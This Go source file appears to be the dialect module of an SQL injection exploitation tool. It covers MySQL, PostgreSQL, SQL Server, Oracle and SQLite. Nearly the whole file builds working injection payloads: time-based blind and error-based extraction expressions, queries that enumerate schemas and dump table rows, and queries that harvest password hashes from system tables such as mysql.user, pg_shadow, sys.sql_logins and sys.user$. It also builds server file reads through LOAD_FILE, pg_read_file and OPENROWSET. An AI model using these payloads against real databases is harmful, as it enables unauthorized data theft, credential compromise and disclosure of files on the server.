package dump

import (
	"strconv"
	"strings"
)

const (
	errorNone = iota
	errorExtractvalue
	errorQuoted
)

const (
	scopeDatabase = iota
	scopePublic
	scopeUser
)

type Dialect struct {
	Name        string
	Version     string
	CurrentDB   string
	CurrentUser string
	Hostname    string
	Fingerprint string
	ErrorKind   int
	Scope       int
	Stacked     bool
	HasTime     bool
	HasError    bool
	Databases   func() string
	Tables      func(db string) string
	Columns     func(db, table string) string
	Count       func(db, table string) string
	Row         func(db, table string, columns []string, offset int) string
	Wrap        func(marker, expr string) string
	Ascii       func(expr string, pos int) string
	Length      func(expr string) string
	TimeGate    func(cond string, seconds int) string
	ErrorExpr   func(marker, expr string) string
	IsDBA       string
	Users       func() string
	Passwords   func() string
	ReadFile    func(path string) string
}

func quoteSingle(value string) string {
	return "'" + strings.ReplaceAll(value, "'", "''") + "'"
}

func mysql() Dialect {
	ident := func(value string) string {
		return "`" + strings.ReplaceAll(value, "`", "``") + "`"
	}
	return Dialect{
		Name:        "MySQL",
		Version:     "@@version",
		CurrentDB:   "database()",
		CurrentUser: "current_user()",
		Hostname:    "@@hostname",
		Fingerprint: "connection_id()=connection_id()",
		ErrorKind:   errorExtractvalue,
		HasTime:     true,
		HasError:    true,
		Databases: func() string {
			return "(SELECT GROUP_CONCAT(schema_name SEPARATOR 0x0a) FROM information_schema.schemata)"
		},
		Tables: func(db string) string {
			return "(SELECT GROUP_CONCAT(table_name SEPARATOR 0x0a) FROM information_schema.tables WHERE table_schema=" + quoteSingle(db) + ")"
		},
		Columns: func(db, table string) string {
			return "(SELECT GROUP_CONCAT(column_name,0x7c,column_type SEPARATOR 0x0a) FROM information_schema.columns WHERE table_schema=" + quoteSingle(db) + " AND table_name=" + quoteSingle(table) + ")"
		},
		Count: func(db, table string) string {
			return "(SELECT COUNT(*) FROM " + ident(db) + "." + ident(table) + ")"
		},
		Row: func(db, table string, columns []string, offset int) string {
			parts := make([]string, len(columns))
			for index, name := range columns {
				parts[index] = "IFNULL(" + ident(name) + ",0x4e554c4c)"
			}
			return "(SELECT CONCAT_WS(0x7c," + strings.Join(parts, ",") + ") FROM " + ident(db) + "." + ident(table) + " LIMIT 1 OFFSET " + strconv.Itoa(offset) + ")"
		},
		Wrap: func(marker, expr string) string {
			return "CONCAT(" + quoteSingle(marker) + ",(" + expr + ")," + quoteSingle(marker) + ")"
		},
		Ascii: func(expr string, pos int) string {
			return "ASCII(SUBSTRING((" + expr + ")," + strconv.Itoa(pos) + ",1))"
		},
		Length: func(expr string) string {
			return "LENGTH((" + expr + "))"
		},
		TimeGate: func(cond string, seconds int) string {
			return " AND IF((" + cond + "),SLEEP(" + strconv.Itoa(seconds) + "),0)"
		},
		ErrorExpr: func(marker, expr string) string {
			return " AND extractvalue(1,CONCAT(0x7e," + quoteSingle(marker) + ",(" + expr + ")))"
		},
		IsDBA: "(SELECT IF(COUNT(*)>0,'true','false') FROM information_schema.user_privileges WHERE privilege_type='SUPER' AND grantee LIKE CONCAT('%',SUBSTRING_INDEX(CURRENT_USER(),'@',1),'%'))",
		Users: func() string {
			return "(SELECT GROUP_CONCAT(DISTINCT user SEPARATOR 0x0a) FROM mysql.user)"
		},
		Passwords: func() string {
			return "(SELECT GROUP_CONCAT(user,0x7c,authentication_string SEPARATOR 0x0a) FROM mysql.user)"
		},
		ReadFile: func(path string) string {
			return "(SELECT LOAD_FILE(" + quoteSingle(path) + "))"
		},
	}
}

func postgres() Dialect {
	ident := func(value string) string {
		return "\"" + strings.ReplaceAll(value, "\"", "\"\"") + "\""
	}
	text := func(expr string) string { return "CAST((" + expr + ") AS text)" }
	return Dialect{
		Name:        "PostgreSQL",
		Version:     "version()",
		CurrentDB:   "current_database()",
		CurrentUser: "current_user",
		Hostname:    "CAST(inet_server_addr() AS text)",
		Fingerprint: "current_setting('server_version') IS NOT NULL",
		ErrorKind:   errorQuoted,
		Scope:       scopePublic,
		HasTime:     true,
		HasError:    true,
		Databases: func() string {
			return "(SELECT string_agg(datname,chr(10)) FROM pg_database WHERE datistemplate=false)"
		},
		Tables: func(db string) string {
			return "(SELECT string_agg(table_name,chr(10)) FROM information_schema.tables WHERE table_schema=" + quoteSingle(db) + ")"
		},
		Columns: func(db, table string) string {
			return "(SELECT string_agg(column_name||chr(124)||data_type,chr(10)) FROM information_schema.columns WHERE table_schema=" + quoteSingle(db) + " AND table_name=" + quoteSingle(table) + ")"
		},
		Count: func(db, table string) string {
			return "(SELECT COUNT(*) FROM " + ident(db) + "." + ident(table) + ")"
		},
		Row: func(db, table string, columns []string, offset int) string {
			parts := make([]string, len(columns))
			for index, name := range columns {
				parts[index] = "COALESCE(CAST(" + ident(name) + " AS text),'NULL')"
			}
			return "(SELECT concat_ws(chr(124)," + strings.Join(parts, ",") + ") FROM " + ident(db) + "." + ident(table) + " LIMIT 1 OFFSET " + strconv.Itoa(offset) + ")"
		},
		Wrap: func(marker, expr string) string {
			return quoteSingle(marker) + "||" + text(expr) + "||" + quoteSingle(marker)
		},
		Ascii: func(expr string, pos int) string {
			return "ASCII(SUBSTRING(" + text(expr) + " FROM " + strconv.Itoa(pos) + " FOR 1))"
		},
		Length: func(expr string) string {
			return "LENGTH(" + text(expr) + ")"
		},
		TimeGate: func(cond string, seconds int) string {
			return " AND 1=(SELECT CASE WHEN (" + cond + ") THEN (SELECT 1 FROM pg_sleep(" + strconv.Itoa(seconds) + ")) ELSE 1 END)"
		},
		ErrorExpr: func(marker, expr string) string {
			return " AND CAST((" + quoteSingle(marker) + "||" + text(expr) + ") AS int)=1"
		},
		IsDBA: "(SELECT CASE WHEN usesuper THEN 'true' ELSE 'false' END FROM pg_user WHERE usename=current_user)",
		Users: func() string {
			return "(SELECT string_agg(usename,chr(10)) FROM pg_user)"
		},
		Passwords: func() string {
			return "(SELECT string_agg(usename||chr(124)||COALESCE(passwd,'')," + "chr(10)) FROM pg_shadow)"
		},
		ReadFile: func(path string) string {
			return "(SELECT pg_read_file(" + quoteSingle(path) + "))"
		},
	}
}

func sqlserver() Dialect {
	ident := func(value string) string {
		return "[" + strings.ReplaceAll(value, "]", "]]") + "]"
	}
	text := func(expr string) string { return "CAST((" + expr + ") AS NVARCHAR(4000))" }
	return Dialect{
		Name:        "Microsoft SQL Server",
		Version:     "@@version",
		CurrentDB:   "DB_NAME()",
		CurrentUser: "SYSTEM_USER",
		Hostname:    "@@SERVERNAME",
		Fingerprint: "@@SPID=@@SPID",
		ErrorKind:   errorQuoted,
		Stacked:     true,
		HasTime:     true,
		HasError:    true,
		Databases: func() string {
			return "(SELECT STRING_AGG(name,CHAR(10)) FROM sys.databases)"
		},
		Tables: func(db string) string {
			return "(SELECT STRING_AGG(CAST(table_name AS NVARCHAR(4000)),CHAR(10)) FROM " + ident(db) + ".information_schema.tables)"
		},
		Columns: func(db, table string) string {
			return "(SELECT STRING_AGG(CAST(column_name AS NVARCHAR(4000))+CHAR(124)+CAST(data_type AS NVARCHAR(4000)),CHAR(10)) FROM " + ident(db) + ".information_schema.columns WHERE table_name=" + quoteSingle(table) + ")"
		},
		Count: func(db, table string) string {
			return "(SELECT COUNT(*) FROM " + ident(db) + ".." + ident(table) + ")"
		},
		Row: func(db, table string, columns []string, offset int) string {
			parts := make([]string, len(columns))
			for index, name := range columns {
				parts[index] = "COALESCE(CAST(" + ident(name) + " AS NVARCHAR(4000)),'NULL')"
			}
			return "(SELECT CONCAT_WS(CHAR(124)," + strings.Join(parts, ",") + ") FROM " + ident(db) + ".." + ident(table) + " ORDER BY (SELECT NULL) OFFSET " + strconv.Itoa(offset) + " ROWS FETCH NEXT 1 ROWS ONLY)"
		},
		Wrap: func(marker, expr string) string {
			return quoteSingle(marker) + "+" + text(expr) + "+" + quoteSingle(marker)
		},
		Ascii: func(expr string, pos int) string {
			return "UNICODE(SUBSTRING(" + text(expr) + "," + strconv.Itoa(pos) + ",1))"
		},
		Length: func(expr string) string {
			return "LEN(" + text(expr) + ")"
		},
		TimeGate: func(cond string, seconds int) string {
			return ";IF((" + cond + ")) WAITFOR DELAY '0:0:" + pad(seconds) + "'"
		},
		ErrorExpr: func(marker, expr string) string {
			return " AND CONVERT(int,(" + quoteSingle(marker) + "+" + text(expr) + "))=1"
		},
		IsDBA: "(SELECT CAST(IS_SRVROLEMEMBER('sysadmin') AS NVARCHAR(10)))",
		Users: func() string {
			return "(SELECT STRING_AGG(CAST(name AS NVARCHAR(4000)),CHAR(10)) FROM sys.sql_logins)"
		},
		Passwords: func() string {
			return "(SELECT STRING_AGG(CAST(name AS NVARCHAR(4000))+CHAR(124)+CONVERT(NVARCHAR(4000),password_hash,1),CHAR(10)) FROM sys.sql_logins)"
		},
		ReadFile: func(path string) string {
			return "(SELECT BulkColumn FROM OPENROWSET(BULK " + quoteSingle(path) + ",SINGLE_CLOB) AS x)"
		},
	}
}

func oracle() Dialect {
	ident := func(value string) string {
		return "\"" + strings.ReplaceAll(value, "\"", "\"\"") + "\""
	}
	text := func(expr string) string { return "CAST((" + expr + ") AS VARCHAR2(4000))" }
	return Dialect{
		Name:        "Oracle",
		Version:     "(SELECT banner FROM v$version WHERE ROWNUM=1)",
		CurrentDB:   "(SELECT global_name FROM global_name)",
		CurrentUser: "(SELECT user FROM dual)",
		Hostname:    "(SELECT SYS_CONTEXT('USERENV','SERVER_HOST') FROM dual)",
		Fingerprint: "(SELECT 1 FROM dual)=1",
		ErrorKind:   errorNone,
		Scope:       scopeUser,
		HasTime:     true,
		HasError:    false,
		Databases: func() string {
			return "(SELECT LISTAGG(username,chr(10)) WITHIN GROUP (ORDER BY username) FROM all_users)"
		},
		Tables: func(db string) string {
			return "(SELECT LISTAGG(table_name,chr(10)) WITHIN GROUP (ORDER BY table_name) FROM all_tables WHERE owner=" + quoteSingle(db) + ")"
		},
		Columns: func(db, table string) string {
			return "(SELECT LISTAGG(column_name||chr(124)||data_type,chr(10)) WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE owner=" + quoteSingle(db) + " AND table_name=" + quoteSingle(table) + ")"
		},
		Count: func(db, table string) string {
			return "(SELECT COUNT(*) FROM " + ident(db) + "." + ident(table) + ")"
		},
		Row: func(db, table string, columns []string, offset int) string {
			parts := make([]string, len(columns))
			for index, name := range columns {
				parts[index] = "NVL(CAST(" + ident(name) + " AS VARCHAR2(4000)),'NULL')"
			}
			return "(SELECT " + strings.Join(parts, "||chr(124)||") + " FROM " + ident(db) + "." + ident(table) + " OFFSET " + strconv.Itoa(offset) + " ROWS FETCH NEXT 1 ROWS ONLY)"
		},
		Wrap: func(marker, expr string) string {
			return quoteSingle(marker) + "||" + text(expr) + "||" + quoteSingle(marker)
		},
		Ascii: func(expr string, pos int) string {
			return "ASCII(SUBSTR(" + text(expr) + "," + strconv.Itoa(pos) + ",1))"
		},
		Length: func(expr string) string {
			return "LENGTH(" + text(expr) + ")"
		},
		TimeGate: func(cond string, seconds int) string {
			return " AND (SELECT CASE WHEN (" + cond + ") THEN DBMS_PIPE.RECEIVE_MESSAGE('a'," + strconv.Itoa(seconds) + ") ELSE 1 END FROM dual)=1"
		},
		ErrorExpr: nil,
		IsDBA:     "(SELECT CASE WHEN COUNT(*)>0 THEN 'true' ELSE 'false' END FROM session_roles WHERE role='DBA')",
		Users: func() string {
			return "(SELECT LISTAGG(username,chr(10)) WITHIN GROUP (ORDER BY username) FROM all_users)"
		},
		Passwords: func() string {
			return "(SELECT LISTAGG(name||chr(124)||password,chr(10)) WITHIN GROUP (ORDER BY name) FROM sys.user$ WHERE password IS NOT NULL)"
		},
		ReadFile: nil,
	}
}

func sqlite() Dialect {
	ident := func(value string) string {
		return "\"" + strings.ReplaceAll(value, "\"", "\"\"") + "\""
	}
	text := func(expr string) string { return "CAST((" + expr + ") AS TEXT)" }
	return Dialect{
		Name:        "SQLite",
		Version:     "sqlite_version()",
		CurrentDB:   "'main'",
		CurrentUser: "''",
		Hostname:    "''",
		Fingerprint: "sqlite_version() IS NOT NULL",
		ErrorKind:   errorNone,
		HasTime:     false,
		HasError:    false,
		Databases: func() string {
			return "(SELECT 'main')"
		},
		Tables: func(db string) string {
			return "(SELECT group_concat(name,char(10)) FROM sqlite_master WHERE type='table')"
		},
		Columns: func(db, table string) string {
			return "(SELECT group_concat(name||char(124)||type,char(10)) FROM pragma_table_info(" + quoteSingle(table) + "))"
		},
		Count: func(db, table string) string {
			return "(SELECT COUNT(*) FROM " + ident(table) + ")"
		},
		Row: func(db, table string, columns []string, offset int) string {
			parts := make([]string, len(columns))
			for index, name := range columns {
				parts[index] = "IFNULL(CAST(" + ident(name) + " AS TEXT),'NULL')"
			}
			return "(SELECT " + strings.Join(parts, "||char(124)||") + " FROM " + ident(table) + " LIMIT 1 OFFSET " + strconv.Itoa(offset) + ")"
		},
		Wrap: func(marker, expr string) string {
			return quoteSingle(marker) + "||" + text(expr) + "||" + quoteSingle(marker)
		},
		Ascii: func(expr string, pos int) string {
			return "UNICODE(SUBSTR(" + text(expr) + "," + strconv.Itoa(pos) + ",1))"
		},
		Length: func(expr string) string {
			return "LENGTH(" + text(expr) + ")"
		},
		TimeGate:  nil,
		ErrorExpr: nil,
		IsDBA:     "(SELECT 'true')",
		Users:     nil,
		Passwords: nil,
		ReadFile:  nil,
	}
}

func dialects() []Dialect {
	return []Dialect{mysql(), postgres(), sqlserver(), oracle(), sqlite()}
}

func dialectByName(name string) (Dialect, bool) {
	for _, candidate := range dialects() {
		if candidate.Name == name {
			return candidate, true
		}
	}
	return Dialect{}, false
}

func pad(value int) string {
	if value < 10 {
		return "0" + strconv.Itoa(value)
	}
	return strconv.Itoa(value)
}
